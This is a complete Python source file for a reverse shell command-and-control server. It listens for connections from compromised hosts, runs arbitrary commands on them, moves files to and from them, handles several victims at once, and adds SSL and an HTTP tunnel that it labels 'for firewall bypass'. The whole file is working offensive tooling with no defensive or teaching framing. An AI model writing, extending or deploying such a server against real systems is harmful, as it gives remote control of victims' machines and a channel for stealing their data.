#!/usr/bin/env python3
"""
Advanced Reverse Shell Server
A feature-rich reverse shell server with encryption, multi-client support, and advanced capabilities.
"""

import socket
import json
import base64
import sys
import argparse
import logging
import threading
import time
import os
import ssl
import struct
from datetime import datetime
from pathlib import Path
import readline  # For command history
from http.server import HTTPServer, BaseHTTPRequestHandler
import urllib.parse

class HTTPTunnelHandler(BaseHTTPRequestHandler):
    """HTTP request handler for tunneling."""
    
    def __init__(self, server_instance, *args, **kwargs):
        self.server_instance = server_instance
        super().__init__(*args, **kwargs)
    
    def do_POST(self):
        """Handle POST requests for HTTP tunneling."""
        try:
            content_length = int(self.headers.get('Content-Length', 0))
            post_data = self.rfile.read(content_length)
            
            # Parse form data
            parsed = urllib.parse.parse_qs(post_data.decode('utf-8'))
            if 'data' in parsed:
                encoded_data = parsed['data'][0]
                data = base64.b64decode(encoded_data)
                
                # Process data (simplified - would need proper client handling)
                response_data = b"OK"
                
                # Send response
                self.send_response(200)
                self.send_header('Content-Type', 'application/octet-stream')
                self.send_header('Content-Length', len(response_data))
                self.end_headers()
                self.wfile.write(response_data)
        except Exception as e:
            self.send_error(500, str(e))
    
    def log_message(self, format, *args):
        """Suppress default logging."""
        pass

class ReverseShellServer:
    def __init__(self, host, port, use_ssl=False, cert_file=None, key_file=None, max_clients=10, 
                 enable_http_tunnel=False, http_path="/api/data"):
        """
        Initialize the reverse shell server.
        
        Args:
            host: Hostname or IP to bind to
            port: Port number to listen on
            use_ssl: Enable SSL/TLS encryption
            cert_file: Path to SSL certificate file
            key_file: Path to SSL private key file
            max_clients: Maximum number of concurrent clients
            enable_http_tunnel: Enable HTTP tunneling support
            http_path: HTTP path for tunneling
        """
        self.host = host
        self.port = port
        self.use_ssl = use_ssl
        self.cert_file = cert_file
        self.key_file = key_file
        self.max_clients = max_clients
        self.enable_http_tunnel = enable_http_tunnel
        self.http_path = http_path
        self.clients = {}
        self.current_client = None
        self.running = False
        self.listener = None
        self.http_server = None
        
        # Setup logging
        self.setup_logging()
        
        # Command history
        self.command_history = []
        
    def setup_logging(self):
        """Setup logging configuration."""
        try:
            logging.basicConfig(
                level=logging.INFO,
                format='%(asctime)s - %(levelname)s - %(message)s',
                handlers=[
                    logging.FileHandler('server.log'),
                    logging.StreamHandler(sys.stdout)
                ]
            )
            self.logger = logging.getLogger(__name__)
        except Exception as e:
            print(f"Error setting up logging: {e}")
            self.logger = None
    
    def log(self, message, level='info'):
        """Log a message."""
        if self.logger:
            if level == 'error':
                self.logger.error(message)
            elif level == 'warning':
                self.logger.warning(message)
            else:
                self.logger.info(message)
    
    def start_server(self):
        """Start the server and listen for connections."""
        try:
            # Start HTTP tunnel server if enabled
            if self.enable_http_tunnel:
                self._start_http_tunnel()
            
            self.listener = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            self.listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            self.listener.bind((self.host, self.port))
            self.listener.listen(self.max_clients)
            self.running = True
            
            self.log(f"Server started on {self.host}:{self.port}")
            if self.use_ssl:
                self.log("SSL/TLS encryption enabled")
            if self.enable_http_tunnel:
                self.log(f"HTTP tunneling enabled on port {self.port if self.port in [80, 443] else 8080}")
            
            print(f"[+] Server listening on {self.host}:{self.port}")
            if self.enable_http_tunnel:
                print(f"[+] HTTP tunnel available at http://{self.host}:{self.port if self.port in [80, 443] else 8080}{self.http_path}")
            print(f"[+] Waiting for connections...")
            print(f"[+] Press Ctrl+C to stop the server\n")
            
            while self.running:
                try:
                    client_socket, address = self.listener.accept()
                    self.log(f"New connection from {address[0]}:{address[1]}")
                    
                    # Wrap with SSL if enabled
                    if self.use_ssl:
                        try:
                            context = ssl.create_default_context(ssl.Purpose.CLIENT_AUTH)
                            if self.cert_file and self.key_file:
                                context.load_cert_chain(self.cert_file, self.key_file)
                            client_socket = context.wrap_socket(client_socket, server_side=True)
                            self.log(f"SSL connection established with {address[0]}:{address[1]}")
                        except Exception as e:
                            self.log(f"SSL error: {e}", 'error')
                            client_socket.close()
                            continue
                    
                    # Handle client in a new thread
                    client_id = f"{address[0]}:{address[1]}"
                    client_thread = threading.Thread(
                        target=self.handle_client,
                        args=(client_socket, address, client_id),
                        daemon=True
                    )
                    client_thread.start()
                    
                except KeyboardInterrupt:
                    self.log("Server stopped by user")
                    break
                except Exception as e:
                    self.log(f"Error accepting connection: {e}", 'error')
        
        except OSError as e:
            self.log(f"Error starting server: {e}", 'error')
            print(f"[-] Error: {e}")
        finally:
            self.cleanup()
    
    def handle_client(self, client_socket, address, client_id):
        """Handle a client connection."""
        try:
            self.clients[client_id] = {
                'socket': client_socket,
                'address': address,
                'connected_at': datetime.now(),
                'last_activity': datetime.now()
            }
            
            # If no current client, set this as current
            if not self.current_client:
                self.current_client = client_id
                print(f"\n[+] New client connected: {address[0]}:{address[1]}")
                print(f"[+] Client ID: {client_id}")
                print(f"[+] This is now the active client\n")
            
            # Receive initial system info
            system_info = self.receive_data(client_socket)
            if system_info and isinstance(system_info, dict):
                if system_info.get('type') == 'system_info':
                    print("\n" + "="*60)
                    print("SYSTEM INFORMATION")
                    print("="*60)
                    print(system_info.get('data', ''))
                    print("="*60 + "\n")
            
            # Interactive shell
            self.interactive_shell(client_socket, client_id)
            
        except Exception as e:
            self.log(f"Error handling client {client_id}: {e}", 'error')
        finally:
            self.disconnect_client(client_id)
    
    def send_data(self, client_socket, data):
        """
        Send data to a client with proper framing.
        
        Args:
            client_socket: Client socket
            data: Data to send (dict, str, or bytes)
        """
        try:
            if isinstance(data, dict):
                json_data = json.dumps(data)
            elif isinstance(data, str):
                json_data = data
            elif isinstance(data, bytes):
                json_data = base64.b64encode(data).decode('utf-8')
            else:
                json_data = str(data)
            
            # Send length prefix
            encoded = json_data.encode('utf-8')
            length = struct.pack('>I', len(encoded))
            client_socket.sendall(length + encoded)
            
        except BrokenPipeError:
            raise ConnectionError("Client disconnected")
        except Exception as e:
            self.log(f"Error sending data: {e}", 'error')
            raise
    
    def receive_data(self, client_socket):
        """
        Receive data from a client with proper framing.
        
        Args:
            client_socket: Client socket
            
        Returns:
            Decoded data (dict, str, or None on error)
        """
        try:
            # Receive length prefix
            length_data = self._recv_all(client_socket, 4)
            if not length_data:
                return None
            
            length = struct.unpack('>I', length_data)[0]
            
            # Receive actual data
            json_data = self._recv_all(client_socket, length).decode('utf-8')
            
            try:
                return json.loads(json_data)
            except json.JSONDecodeError:
                return json_data
                
        except ConnectionResetError:
            raise ConnectionError("Client disconnected")
        except Exception as e:
            self.log(f"Error receiving data: {e}", 'error')
            return None
    
    def _recv_all(self, sock, size):
        """Receive exactly 'size' bytes from the socket."""
        data = b''
        while len(data) < size:
            chunk = sock.recv(size - len(data))
            if not chunk:
                raise ConnectionResetError("Connection closed")
            data += chunk
        return data
    
    def execute_command(self, client_socket, command):
        """
        Execute a command on the client.
        
        Args:
            client_socket: Client socket
            command: Command string
        """
        try:
            # Send command
            self.send_data(client_socket, {
                'type': 'command',
                'data': command
            })
            
            # Receive result
            result = self.receive_data(client_socket)
            
            if result and isinstance(result, dict):
                if result.get('type') == 'result':
                    return result.get('data', '')
                elif result.get('type') == 'error':
                    return f"Error: {result.get('data', 'Unknown error')}"
            else:
                return result if result else "No response"
                
        except ConnectionError as e:
            return f"Connection error: {e}"
        except Exception as e:
            return f"Error: {e}"
    
    def download_file(self, client_socket, remote_path, local_path):
        """
        Download a file from the client.
        
        Args:
            client_socket: Client socket
            remote_path: Path on client
            local_path: Local save path
        """
        try:
            # Send download command
            self.send_data(client_socket, {
                'type': 'download',
                'data': remote_path
            })
            
            # Receive file data
            result = self.receive_data(client_socket)
            
            if result and isinstance(result, dict):
                if result.get('type') == 'download_result':
                    file_data = result.get('data', {})
                    
                    if file_data.get('status') == 'success':
                        # Decode and save file
                        file_content = base64.b64decode(file_data.get('data', ''))
                        file_size = file_data.get('size', 0)
                        file_hash = file_data.get('hash', '')
                        filename = file_data.get('filename', os.path.basename(local_path))
                        
                        # Create directory if needed
                        os.makedirs(os.path.dirname(local_path) if os.path.dirname(local_path) else '.', exist_ok=True)
                        
                        with open(local_path, 'wb') as f:
                            f.write(file_content)
                        
                        return f"File downloaded: {local_path} ({file_size} bytes, MD5: {file_hash})"
                    else:
                        return f"Error: {file_data.get('message', 'Download failed')}"
            
            return "Error: Invalid response from client"
            
        except Exception as e:
            return f"Error downloading file: {e}"
    
    def upload_file(self, client_socket, local_path, remote_path):
        """
        Upload a file to the client.
        
        Args:
            client_socket: Client socket
            local_path: Local file path
            remote_path: Remote save path
        """
        try:
            if not os.path.exists(local_path):
                return f"Error: File not found: {local_path}"
            
            if not os.path.isfile(local_path):
                return f"Error: Path is not a file: {local_path}"
            
            # Read file
            with open(local_path, 'rb') as f:
                file_data = f.read()
            
            file_size = len(file_data)
            
            # Send upload command with file data
            self.send_data(client_socket, {
                'type': 'upload',
                'path': remote_path,
                'file_data': {
                    'filename': os.path.basename(local_path),
                    'data': base64.b64encode(file_data).decode('utf-8')
                }
            })
            
            # Receive confirmation
            result = self.receive_data(client_socket)
            
            if result and isinstance(result, dict):
                if result.get('type') == 'upload_result':
                    return result.get('data', 'Upload completed')
            
            return "Upload completed"
            
        except Exception as e:
            return f"Error uploading file: {e}"
    
    def list_clients(self):
        """List all connected clients."""
        if not self.clients:
            print("No clients connected")
            return
        
        print("\n" + "="*60)
        print("CONNECTED CLIENTS")
        print("="*60)
        for i, (client_id, client_info) in enumerate(self.clients.items(), 1):
            status = "ACTIVE" if client_id == self.current_client else ""
            print(f"{i}. {client_id} {status}")
            print(f"   Connected: {client_info['connected_at']}")
            print(f"   Last Activity: {client_info['last_activity']}")
        print("="*60 + "\n")
    
    def switch_client(self, client_id):
        """Switch to a different client."""
        if client_id in self.clients:
            self.current_client = client_id
            print(f"[+] Switched to client: {client_id}")
            return True
        else:
            print(f"[-] Client not found: {client_id}")
            return False
    
    def disconnect_client(self, client_id):
        """Disconnect a client."""
        if client_id in self.clients:
            try:
                self.clients[client_id]['socket'].close()
            except:
                pass
            del self.clients[client_id]
            
            if self.current_client == client_id:
                self.current_client = None
                if self.clients:
                    # Switch to first available client
                    self.current_client = list(self.clients.keys())[0]
                    print(f"[+] Switched to client: {self.current_client}")
            
            self.log(f"Client disconnected: {client_id}")
            print(f"[+] Client disconnected: {client_id}")
    
    def interactive_shell(self, client_socket, client_id):
        """Interactive shell interface."""
        while True:
            try:
                # Update last activity
                if client_id in self.clients:
                    self.clients[client_id]['last_activity'] = datetime.now()
                
                # Only show prompt for current client
                if client_id == self.current_client:
                    prompt = f"Shell@{client_id.split(':')[0]}# "
                    command = input(prompt).strip()
                    
                    if not command:
                        continue
                    
                    # Add to history
                    self.command_history.append(command)
                    
                    # Handle special commands
                    if command == 'exit':
                        self.send_data(client_socket, {'type': 'exit', 'data': ''})
                        break
                    elif command == 'clients':
                        self.list_clients()
                        continue
                    elif command.startswith('switch '):
                        new_client = command[7:].strip()
                        if self.switch_client(new_client):
                            # Switch to new client's socket
                            client_socket = self.clients[new_client]['socket']
                            client_id = new_client
                        continue
                    elif command.startswith('download '):
                        parts = command[9:].strip().split(' ', 1)
                        if len(parts) == 2:
                            remote_path, local_path = parts
                            result = self.download_file(client_socket, remote_path, local_path)
                            print(result)
                        else:
                            print("Usage: download <remote_path> <local_path>")
                        continue
                    elif command.startswith('upload '):
                        parts = command[7:].strip().split(' ', 1)
                        if len(parts) == 2:
                            local_path, remote_path = parts
                            result = self.upload_file(client_socket, local_path, remote_path)
                            print(result)
                        else:
                            print("Usage: upload <local_path> <remote_path>")
                        continue
                    elif command == 'help':
                        self.show_help()
                        continue
                    elif command == 'info':
                        result = self.execute_command(client_socket, 'system_info')
                        print(result)
                        continue
                    else:
                        # Execute command
                        result = self.execute_command(client_socket, command)
                        print(result)
                else:
                    # For non-active clients, just keep connection alive
                    time.sleep(1)
                    
            except ConnectionError:
                break
            except KeyboardInterrupt:
                print("\n[!] Interrupted")
                break
            except Exception as e:
                self.log(f"Error in interactive shell: {e}", 'error')
                break
    
    def show_help(self):
        """Show help message."""
        print("""
Available Commands:
  <command>              - Execute command on client
  download <remote> <local> - Download file from client
  upload <local> <remote>   - Upload file to client
  clients                 - List all connected clients
  switch <client_id>      - Switch to different client
  info                    - Show client system information
  exit                    - Exit shell (client stays connected)
  help                    - Show this help message
        """)
    
    def _start_http_tunnel(self):
        """Start HTTP tunnel server."""
        try:
            http_port = self.port if self.port in [80, 443] else 8080
            handler = lambda *args, **kwargs: HTTPTunnelHandler(self, *args, **kwargs)
            self.http_server = HTTPServer((self.host, http_port), handler)
            
            if self.use_ssl and self.cert_file and self.key_file:
                import ssl
                context = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
                context.load_cert_chain(self.cert_file, self.key_file)
                self.http_server.socket = context.wrap_socket(self.http_server.socket, server_side=True)
            
            http_thread = threading.Thread(target=self.http_server.serve_forever, daemon=True)
            http_thread.start()
            self.log(f"HTTP tunnel server started on port {http_port}")
        except Exception as e:
            self.log(f"Error starting HTTP tunnel: {e}", 'error')
    
    def cleanup(self):
        """Clean up resources."""
        try:
            # Close all client connections
            for client_id, client_info in list(self.clients.items()):
                try:
                    client_info['socket'].close()
                except:
                    pass
            
            # Close HTTP server
            if self.http_server:
                self.http_server.shutdown()
            
            # Close listener
            if self.listener:
                self.listener.close()
            
            self.log("Server stopped")
            print("\n[+] Server stopped")
            
        except Exception as e:
            self.log(f"Error during cleanup: {e}", 'error')

def main():
    """Main function."""
    parser = argparse.ArgumentParser(
        description='Advanced Reverse Shell Server',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  python3 server.py --host 0.0.0.0 --port 4444
  python3 server.py --host 192.168.1.100 --port 8080 --ssl
  python3 server.py --port 80 --http-tunnel
  python3 server.py --port 443 --ssl --http-tunnel --cert cert.pem --key key.pem
        """
    )
    
    parser.add_argument(
        '--host', '-H',
        type=str,
        default='0.0.0.0',
        help='Host to bind to (default: 0.0.0.0)'
    )
    
    parser.add_argument(
        '--port', '-p',
        type=int,
        default=4444,
        help='Port to listen on (default: 4444)'
    )
    
    parser.add_argument(
        '--ssl',
        action='store_true',
        help='Enable SSL/TLS encryption'
    )
    
    parser.add_argument(
        '--cert',
        type=str,
        help='Path to SSL certificate file'
    )
    
    parser.add_argument(
        '--key',
        type=str,
        help='Path to SSL private key file'
    )
    
    parser.add_argument(
        '--max-clients', '-m',
        type=int,
        default=10,
        help='Maximum number of concurrent clients (default: 10)'
    )
    
    parser.add_argument(
        '--http-tunnel',
        action='store_true',
        help='Enable HTTP tunneling support (for firewall bypass)'
    )
    
    parser.add_argument(
        '--http-path',
        type=str,
        default='/api/data',
        help='HTTP path for tunneling (default: /api/data)'
    )
    
    args = parser.parse_args()
    
    # Validate SSL arguments
    if args.ssl:
        if args.cert and args.key:
            if not os.path.exists(args.cert):
                print(f"[-] Error: Certificate file not found: {args.cert}")
                sys.exit(1)
            if not os.path.exists(args.key):
                print(f"[-] Error: Key file not found: {args.key}")
                sys.exit(1)
        elif not args.cert and not args.key:
            print("[!] Warning: SSL enabled but no certificate/key provided. Using default context.")
    
    # Create and start server
    server = ReverseShellServer(
        host=args.host,
        port=args.port,
        use_ssl=args.ssl,
        cert_file=args.cert,
        key_file=args.key,
        max_clients=args.max_clients,
        enable_http_tunnel=args.http_tunnel,
        http_path=args.http_path
    )
    
    try:
        server.start_server()
    except KeyboardInterrupt:
        print("\n[!] Shutting down...")
        server.cleanup()
        sys.exit(0)

if __name__ == '__main__':
    main()
